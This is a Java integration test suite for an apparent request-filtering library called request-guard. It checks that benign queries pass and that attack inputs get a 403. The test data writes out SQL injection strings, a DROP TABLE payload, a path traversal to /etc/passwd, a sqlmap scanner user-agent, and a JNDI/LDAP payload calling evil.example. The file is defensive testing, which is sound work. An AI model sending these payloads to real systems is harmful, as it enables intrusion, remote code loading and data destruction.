package io.github.zhangyunan1994.requestguard.boot;

import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.MediaType;
import org.springframework.test.web.servlet.MockMvc;

import java.util.Map;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@SpringBootTest(classes = TestWebApp.class)
@AutoConfigureMockMvc
class BlockModeIntegrationTest {

    @Autowired
    private MockMvc mockMvc;

    @Autowired
    private EventCollector events;

    @BeforeEach
    void reset() {
        events.reset();
    }

    @Test
    void benignQueryIsServed() throws Exception {
        mockMvc.perform(get("/api/search").param("q", "spring boot tutorial"))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.q").value("spring boot tutorial"));
    }

    @Test
    void sqlInjectionQueryIsBlocked() throws Exception {
        mockMvc.perform(get("/api/search").param("q", "1' OR '1'='1"))
                .andExpect(status().isForbidden())
                .andExpect(jsonPath("$.status").value(403))
                .andExpect(jsonPath("$.message").value("Blocked by request-guard"));

        assertEquals(1, events.events().size());
        assertTrue(events.events().get(0).isBlocked());
        assertEquals("GET", events.events().get(0).getMethod());
        assertEquals("/api/search", events.events().get(0).getUri());
    }

    @Test
    void urlEncodedInjectionIsBlocked() throws Exception {
        mockMvc.perform(get("/api/search?q=1%27%20OR%20%271%27%3D%271"))
                .andExpect(status().isForbidden());
    }

    @Test
    void formPostInjectionIsBlocked() throws Exception {
        mockMvc.perform(post("/api/submit")
                        .contentType(MediaType.APPLICATION_FORM_URLENCODED)
                        .param("q", "x'; DROP TABLE logs;--"))
                .andExpect(status().isForbidden());
    }

    @Test
    void jsonBodyInjectionIsBlocked() throws Exception {
        mockMvc.perform(post("/api/echo")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"name\":\"bob' OR '1'='1\"}"))
                .andExpect(status().isForbidden());
    }

    @Test
    void jsonBodyBenignIsServed() throws Exception {
        mockMvc.perform(post("/api/echo")
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"name\":\"alice\",\"tags\":[\"java\",\"spring\"]}"))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.name").value("alice"));
    }

    @Test
    void scannerUserAgentIsBlocked() throws Exception {
        mockMvc.perform(get("/api/search")
                        .header("User-Agent", "sqlmap/1.7.2#stable (http://sqlmap.org)"))
                .andExpect(status().isForbidden());

        assertEquals(1, events.events().size());
        assertTrue(events.events().get(0).getMatches().stream()
                .anyMatch(m -> m.rule().id().equals("scanner-user-agent")));
    }

    @Test
    void mediumSeverityProbePassesUnderHighThreshold() throws Exception {
        // /wp-login.php has no controller mapping: reaching the dispatcher means it was NOT blocked
        mockMvc.perform(get("/wp-login.php"))
                .andExpect(status().isNotFound());
    }

    @Test
    void pathTraversalQueryIsBlocked() throws Exception {
        mockMvc.perform(get("/api/search").param("file", "../../../../etc/passwd"))
                .andExpect(status().isForbidden());
    }

    @Test
    void jndiPayloadIsBlocked() throws Exception {
        mockMvc.perform(get("/api/search").param("q", "${jndi:ldap://evil.example/a}"))
                .andExpect(status().isForbidden());
    }

    @Test
    void eventsCarryMatchContext() throws Exception {
        mockMvc.perform(get("/api/search").param("q", "1 union select a from b--"))
                .andExpect(status().isForbidden());

        RequestGuardDetectionEvent event = events.events().get(0);
        assertTrue(event.getMatches().stream()
                .anyMatch(m -> m.rule().id().equals("sqli-union-select")));
        assertTrue(event.getMatches().stream()
                .allMatch(m -> !m.excerpt().isEmpty()));
    }
}
